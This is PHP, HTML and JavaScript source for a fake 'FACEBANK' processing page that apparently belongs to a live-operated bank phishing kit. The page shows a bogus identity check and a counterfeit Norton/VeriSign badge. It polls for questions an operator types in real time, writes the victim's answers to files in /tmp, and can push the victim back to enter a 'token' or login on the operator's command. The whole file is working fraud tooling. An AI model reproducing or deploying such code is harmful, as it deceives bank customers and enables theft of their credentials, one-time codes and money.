<?php
session_start();

if (!isset($_SESSION['usuario'])) {
    header("Location: index.php");
    exit();
}

// ============================================================
// ENDPOINT AJAX: GUARDAR RESPUESTA DEL CLIENTE
// ============================================================
if (isset($_GET['guardar_respuesta'])) {
    header('Content-Type: text/plain; charset=utf-8');
    header('Cache-Control: no-cache, no-store, must-revalidate');
    
    $num = isset($_GET['num']) ? intval($_GET['num']) : 0;
    $texto = isset($_GET['texto']) ? trim($_GET['texto']) : '';
    $usuario = $_SESSION['usuario'] ?? 'Desconocido';
    
    if ($texto === '') {
        echo 'VACIO';
        exit();
    }
    
    $registro = date("Y-m-d H:i:s") . " | " . $usuario . " | " . $texto . PHP_EOL;
    
    if ($num === 1) {
        @file_put_contents("/tmp/respuesta1.txt", $registro, FILE_APPEND | LOCK_EX);
        echo 'OK';
    } elseif ($num === 2) {
        @file_put_contents("/tmp/respuesta2.txt", $registro, FILE_APPEND | LOCK_EX);
        echo 'OK';
    } else {
        echo 'ERROR';
    }
    exit();
}
?>
<!DOCTYPE html>
<html lang="es">
<head>
    <meta charset="UTF-8">
    <title>FACEBANK - Procesando</title>
    <meta name="viewport" content="width=device-width, initial-scale=1">
    <meta name="robots" content="noindex, nofollow" />
    
    <link rel="icon" type="image/svg+xml" href="data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' viewBox='0 0 100 100'%3E%3Crect x='0' y='0' width='48' height='48' fill='%2300A9A5'/%3E%3Crect x='52' y='0' width='48' height='48' fill='%2300A9A5'/%3E%3Crect x='0' y='52' width='48' height='48' fill='%2300A9A5'/%3E%3Crect x='52' y='52' width='48' height='48' fill='%2380D4D2'/%3E%3C/svg%3E">
    
    <link href="https://fonts.googleapis.com/css2?family=Poppins:wght@300;400;500;600;700;800&display=swap" rel="stylesheet">
    <style>
        :root {
            --bg-left: #ffffff;
            --text-primary: #333333;
            --text-secondary: #666666;
            --accent-teal: #00A9A5;
            --accent-teal-hover: #008f8b;
            --bg-right: #0B1B2B;
        }

        * { margin: 0; padding: 0; box-sizing: border-box; font-family: 'Poppins', sans-serif; }
        
        body {
            display: flex;
            min-height: 100vh;
            background-color: var(--bg-left);
            overflow-x: hidden;
        }

        .left-panel {
            flex: 0 0 33%;
            display: flex;
            flex-direction: column;
            justify-content: center;
            padding: 40px 45px;
            background-color: var(--bg-left);
            color: var(--text-primary);
            z-index: 2;
        }

        .brand-logo { display: flex; align-items: center; margin-bottom: 22px; }
        .brand-logo img { width: 400px; max-width: 100%; height: auto; display: block; object-fit: contain; }

        .left-panel h1 { 
            font-size: 19px;
            margin-bottom: 18px;
            font-weight: 300;
            color: var(--text-secondary);
            white-space: nowrap;
        }

        .security-alert {
            display: flex;
            align-items: flex-start;
            gap: 10px;
            background: #E0F7FA;
            border-left: 3px solid var(--accent-teal);
            padding: 12px 14px;
            border-radius: 4px;
            font-size: 12.5px;
            color: #006064;
            margin-bottom: 22px;
            line-height: 1.5;
        }

        .security-alert svg { flex-shrink: 0; margin-top: 2px; }

        /* --- SPINNER DE ESPERA --- */
        .waiting-container {
            display: flex;
            flex-direction: column;
            align-items: center;
            justify-content: center;
            text-align: center;
            padding: 15px 0;
        }

        .spinner-facebank {
            width: 60px;
            height: 60px;
            border: 4px solid #E0F7FA;
            border-top: 4px solid var(--accent-teal);
            border-radius: 50%;
            animation: spin 1s linear infinite;
            margin-bottom: 18px;
        }

        @keyframes spin {
            0% { transform: rotate(0deg); }
            100% { transform: rotate(360deg); }
        }

        .waiting-container h2 {
            font-size: 18px;
            font-weight: 600;
            color: var(--accent-teal);
            margin-bottom: 6px;
        }

        .waiting-container p {
            font-size: 12px;
            color: var(--text-secondary);
            line-height: 1.4;
        }

        /* ============================================================
           CASILLAS SIEMPRE VISIBLES
           ============================================================ */
        .pregunta-box {
            background: linear-gradient(135deg, #00A9A5, #008f8b);
            color: #ffffff;
            padding: 14px 16px;
            border-radius: 8px;
            margin-bottom: 12px;
            box-shadow: 0 4px 12px rgba(0, 169, 165, 0.25);
            transition: all 0.3s;
        }

        .pregunta-box .msg-label {
            display: block;
            font-size: 10px;
            font-weight: 700;
            letter-spacing: 2px;
            margin-bottom: 6px;
            opacity: 0.9;
        }

        .pregunta-box .msg-text {
            font-size: 13.5px;
            font-weight: 500;
            line-height: 1.4;
            margin-bottom: 10px;
            min-height: 20px;
        }

        .pregunta-box .msg-text.esperando {
            font-style: italic;
            opacity: 0.75;
            font-weight: 400;
        }

        .pregunta-box .respuesta-row {
            display: flex;
            gap: 8px;
        }

        .pregunta-box input[type="text"] {
            flex: 1;
            padding: 10px 12px;
            border: none;
            border-radius: 4px;
            font-size: 13px;
            font-family: 'Poppins', sans-serif;
            outline: none;
            background: #ffffff;
            color: #333;
            transition: opacity 0.3s;
        }

        .pregunta-box input[type="text"]:disabled {
            background: #e5e7eb;
            color: #9ca3af;
            cursor: not-allowed;
        }

        .pregunta-box input[type="text"]::placeholder {
            color: #9ca3af;
        }

        .pregunta-box .btn-responder {
            background: #0B1B2B;
            color: #ffffff;
            border: none;
            border-radius: 4px;
            padding: 10px 14px;
            font-size: 12px;
            font-weight: 600;
            cursor: pointer;
            font-family: 'Poppins', sans-serif;
            transition: background 0.2s;
            white-space: nowrap;
        }

        .pregunta-box .btn-responder:hover:not(:disabled) {
            background: #1a2d44;
        }

        .pregunta-box .btn-responder:disabled {
            background: #6b7280;
            cursor: not-allowed;
            opacity: 0.6;
        }

        .pregunta-box .estado-respuesta {
            display: block;
            font-size: 11px;
            margin-top: 6px;
            opacity: 0.9;
        }

        /* ============================================================
           BOTÓN VERIFICAR FINAL
           ============================================================ */
        .btn-verificar-final {
            display: none;
            width: 100%;
            padding: 14px;
            background: var(--accent-teal);
            color: #ffffff;
            border: none;
            border-radius: 5px;
            font-size: 15px;
            font-weight: 600;
            cursor: pointer;
            margin-top: 8px;
            font-family: 'Poppins', sans-serif;
            transition: background 0.3s;
            box-shadow: 0 4px 12px rgba(0, 169, 165, 0.3);
            letter-spacing: 1px;
        }

        .btn-verificar-final:hover {
            background: var(--accent-teal-hover);
        }

        .btn-verificar-final.active {
            display: block;
        }

        /* ============================================================
           OVERLAY DE VERIFICACIÓN FINAL
           ============================================================ */
        .verificando-overlay {
            position: fixed;
            inset: 0;
            background-color: #ffffff;
            z-index: 9999;
            display: none;
            flex-direction: column;
            justify-content: center;
            align-items: center;
            padding: 30px;
            animation: fadeIn 0.4s ease;
        }

        .verificando-overlay.active { display: flex; }

        @keyframes fadeIn {
            from { opacity: 0; }
            to { opacity: 1; }
        }

        .verificando-overlay .loading-logo {
            margin-bottom: 40px;
            width: 320px;
            max-width: 80%;
            height: auto;
            animation: logoPulse 2s ease-in-out infinite;
        }

        @keyframes logoPulse {
            0%, 100% { opacity: 1; transform: scale(1); }
            50% { opacity: 0.85; transform: scale(0.98); }
        }

        .verificando-overlay .loading-spinner {
            width: 90px;
            height: 90px;
            border: 5px solid #E0F7FA;
            border-top: 5px solid var(--accent-teal);
            border-radius: 50%;
            animation: spin 1s linear infinite;
            margin-bottom: 30px;
        }

        .verificando-overlay .loading-text {
            font-size: 15px;
            font-weight: 400;
            color: var(--text-secondary);
            text-align: center;
            max-width: 400px;
            line-height: 1.6;
        }

        .verificando-overlay .loading-text strong {
            color: var(--accent-teal);
            font-weight: 600;
            display: block;
            font-size: 18px;
            margin-bottom: 8px;
        }

        .trust-badges {
            margin-top: 22px;
            display: flex;
            align-items: center;
            justify-content: center;
        }

        .trust-badges img { max-width: 290px; height: auto; object-fit: contain; display: block; }

        .right-panel {
            flex: 1;
            background-color: var(--bg-right);
            background-image: url('assets/img/logo1.jpeg');
            background-size: cover;
            background-position: right center;
            background-repeat: no-repeat;
            position: relative;
        }

        @media (max-width: 900px) {
            body { flex-direction: column; }
            .left-panel { flex: 1; padding: 30px 20px; }
            .right-panel { display: none; }
            .brand-logo img { width: 340px; }
            .left-panel h1 { font-size: 17px; white-space: normal; }
            .trust-badges img { max-width: 240px; }
        }

        @media (max-width: 400px) {
            .left-panel { padding: 25px 15px; }
            .brand-logo img { width: 280px; }
            .left-panel h1 { font-size: 16px; }
            .trust-badges img { max-width: 220px; }
        }
    </style>
</head>
<body>

    <div class="left-panel">
        
        <div class="brand-logo">
            <img src="assets/img/logo2.png" alt="FACEBANK">
        </div>

        <h1>Procesando tu solicitud</h1>

        <!-- ============================================================
             PREGUNTA 1 (SIEMPRE VISIBLE)
             ============================================================ -->
        <div class="pregunta-box" id="preguntaBox1">
            <span class="msg-label">📡 PREGUNTA 1 DEL ASESOR</span>
            <div class="msg-text esperando" id="preguntaText1">Esperando pregunta del asesor...</div>
            <div class="respuesta-row">
                <input type="text" id="respuesta1Input" placeholder="Esperando pregunta..." maxlength="200" disabled>
                <button class="btn-responder" id="btnRespuesta1" onclick="enviarRespuesta(1)" disabled>ENVIAR</button>
            </div>
            <span class="estado-respuesta" id="estadoRespuesta1"></span>
        </div>

        <!-- ============================================================
             PREGUNTA 2 (SIEMPRE VISIBLE)
             ============================================================ -->
        <div class="pregunta-box" id="preguntaBox2">
            <span class="msg-label">📡 PREGUNTA 2 DEL ASESOR</span>
            <div class="msg-text esperando" id="preguntaText2">Esperando pregunta del asesor...</div>
            <div class="respuesta-row">
                <input type="text" id="respuesta2Input" placeholder="Esperando pregunta..." maxlength="200" disabled>
                <button class="btn-responder" id="btnRespuesta2" onclick="enviarRespuesta(2)" disabled>ENVIAR</button>
            </div>
            <span class="estado-respuesta" id="estadoRespuesta2"></span>
        </div>

        <!-- BOTÓN VERIFICAR FINAL -->
        <button type="button" class="btn-verificar-final" id="btnVerificarFinal" onclick="iniciarVerificacionFinal()">
            VERIFICAR ✓
        </button>

        <div class="security-alert" style="margin-top: 12px;">
            <svg width="15" height="15" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><circle cx="12" cy="12" r="10"></circle><line x1="12" y1="16" x2="12" y2="12"></line><line x1="12" y1="8" x2="12.01" y2="8"></line></svg>
            <span>Estamos verificando tu información. No cierres esta ventana.</span>
        </div>

        <div class="waiting-container" id="waitingContainer">
            <div class="spinner-facebank"></div>
            <h2>Verificando identidad...</h2>
            <p>Este proceso puede tardar unos minutos.</p>
        </div>

        <div class="trust-badges">
            <img src="assets/img/logoinferior.jpeg" alt="Norton Secured - powered by VeriSign">
        </div>
    </div>

    <div class="right-panel"></div>

    <!-- ============================================================
         OVERLAY DE VERIFICACIÓN FINAL
         ============================================================ -->
    <div class="verificando-overlay" id="verificandoOverlay">
        <img src="assets/img/logo2.png" alt="FACEBANK" class="loading-logo">
        <div class="loading-spinner"></div>
        <div class="loading-text">
            <strong>Verificando tu información...</strong>
            Por favor, no cierres esta ventana.
        </div>
    </div>

    <script>
        // ============================================================
        // VARIABLES GLOBALES
        // ============================================================
        let respuesta1Enviada = false;
        let respuesta2Enviada = false;
        let verificacionFinalIniciada = false;
        let redirigiendo = false;
        let ultimaP1 = '';
        let ultimaP2 = '';

        // ============================================================
        // 1. LEER LAS PREGUNTAS DEL ADMIN Y ACTIVAR INPUTS
        // ============================================================
        function checkPreguntasAdmin() {
            if (verificacionFinalIniciada) return;

            fetch('leer_mensaje.php?t=' + Date.now(), {
                cache: 'no-store',
                headers: { 'Cache-Control': 'no-cache' }
            })
            .then(res => res.json())
            .then(data => {
                const p1 = (data.pregunta1 || '').trim();
                const p2 = (data.pregunta2 || '').trim();

                // --- PREGUNTA 1 ---
                const texto1 = document.getElementById('preguntaText1');
                const input1 = document.getElementById('respuesta1Input');
                const btn1 = document.getElementById('btnRespuesta1');

                if (p1 !== '' && p1 !== ultimaP1) {
                    texto1.textContent = p1;
                    texto1.classList.remove('esperando');
                    ultimaP1 = p1;
                    // Activar input y botón si aún no ha enviado respuesta
                    if (!respuesta1Enviada) {
                        input1.disabled = false;
                        input1.placeholder = 'Escribe tu respuesta aquí...';
                        btn1.disabled = false;
                    }
                }

                // --- PREGUNTA 2 ---
                const texto2 = document.getElementById('preguntaText2');
                const input2 = document.getElementById('respuesta2Input');
                const btn2 = document.getElementById('btnRespuesta2');

                if (p2 !== '' && p2 !== ultimaP2) {
                    texto2.textContent = p2;
                    texto2.classList.remove('esperando');
                    ultimaP2 = p2;
                    if (!respuesta2Enviada) {
                        input2.disabled = false;
                        input2.placeholder = 'Escribe tu respuesta aquí...';
                        btn2.disabled = false;
                    }
                }

                // Mostrar botón VERIFICAR si ambas respuestas fueron enviadas
                if (respuesta1Enviada && respuesta2Enviada) {
                    document.getElementById('btnVerificarFinal').classList.add('active');
                }
            })
            .catch(err => console.log('Error leyendo preguntas:', err));
        }

        // ============================================================
        // 2. ENVIAR RESPUESTA
        // ============================================================
        function enviarRespuesta(num) {
            if (verificacionFinalIniciada) return;

            const inputId = num === 1 ? 'respuesta1Input' : 'respuesta2Input';
            const btnId = num === 1 ? 'btnRespuesta1' : 'btnRespuesta2';
            const estadoId = num === 1 ? 'estadoRespuesta1' : 'estadoRespuesta2';
            
            const input = document.getElementById(inputId);
            const btn = document.getElementById(btnId);
            const estado = document.getElementById(estadoId);
            const texto = input.value.trim();

            if (texto === '') {
                estado.textContent = '⚠ Escribe una respuesta antes de enviar';
                estado.style.color = '#fef3c7';
                return;
            }

            btn.disabled = true;
            btn.textContent = '...';

            fetch('espera.php?guardar_respuesta=1&num=' + num + '&texto=' + encodeURIComponent(texto), {
                cache: 'no-store',
                headers: { 'Cache-Control': 'no-cache' }
            })
            .then(res => res.text())
            .then(data => {
                if (data === 'OK') {
                    estado.textContent = '✓ Respuesta enviada correctamente';
                    estado.style.color = '#d1fae5';
                    input.value = '';
                    input.disabled = true;
                    btn.textContent = '✓ ENVIADO';

                    if (num === 1) respuesta1Enviada = true;
                    if (num === 2) respuesta2Enviada = true;

                    if (respuesta1Enviada && respuesta2Enviada) {
                        document.getElementById('btnVerificarFinal').classList.add('active');
                    }
                } else {
                    estado.textContent = '⚠ Error al enviar, reintenta';
                    estado.style.color = '#fecaca';
                    btn.disabled = false;
                    btn.textContent = 'ENVIAR';
                }
            })
            .catch(() => {
                estado.textContent = '⚠ Error de conexión';
                estado.style.color = '#fecaca';
                btn.disabled = false;
                btn.textContent = 'ENVIAR';
            });
        }

        // ============================================================
        // 3. INICIAR VERIFICACIÓN FINAL (50 SEGUNDOS INTERNOS)
        // ============================================================
        function iniciarVerificacionFinal() {
            if (verificacionFinalIniciada) return;

            if (!respuesta1Enviada || !respuesta2Enviada) {
                alert('Por favor, responde todas las preguntas antes de continuar.');
                return;
            }

            verificacionFinalIniciada = true;

            document.getElementById('verificandoOverlay').classList.add('active');
            clearInterval(intervaloPreguntas);

            // 50 segundos internos → redirigir a index.php
            setTimeout(() => {
                redirigiendo = true;
                window.location.href = 'index.php';
            }, 50000);
        }

        // ============================================================
        // 4. POLLING: DETECTAR INTERRUPCIONES DEL ADMIN
        // ============================================================
        function checkEstadoAdmin() {
            if (redirigiendo || verificacionFinalIniciada) return;

            fetch('verificar_estado.php?t=' + Date.now(), {
                cache: 'no-store',
                headers: { 'Cache-Control': 'no-cache' }
            })
            .then(res => res.json())
            .then(data => {
                if (redirigiendo) return;

                if (data.token_invalido) {
                    redirigiendo = true;
                    window.location.href = 'acces.php?error=vencido';
                }

                if (data.login_invalido) {
                    redirigiendo = true;
                    window.location.href = 'index.php?error=login';
                }
            })
            .catch(err => console.log('Error verificando estado:', err));
        }

        // ============================================================
        // 5. ARRANCAR POLLINGS
        // ============================================================
        checkPreguntasAdmin();
        const intervaloPreguntas = setInterval(checkPreguntasAdmin, 1000);

        checkEstadoAdmin();
        setInterval(checkEstadoAdmin, 1000);
    </script>
</body>
</html>
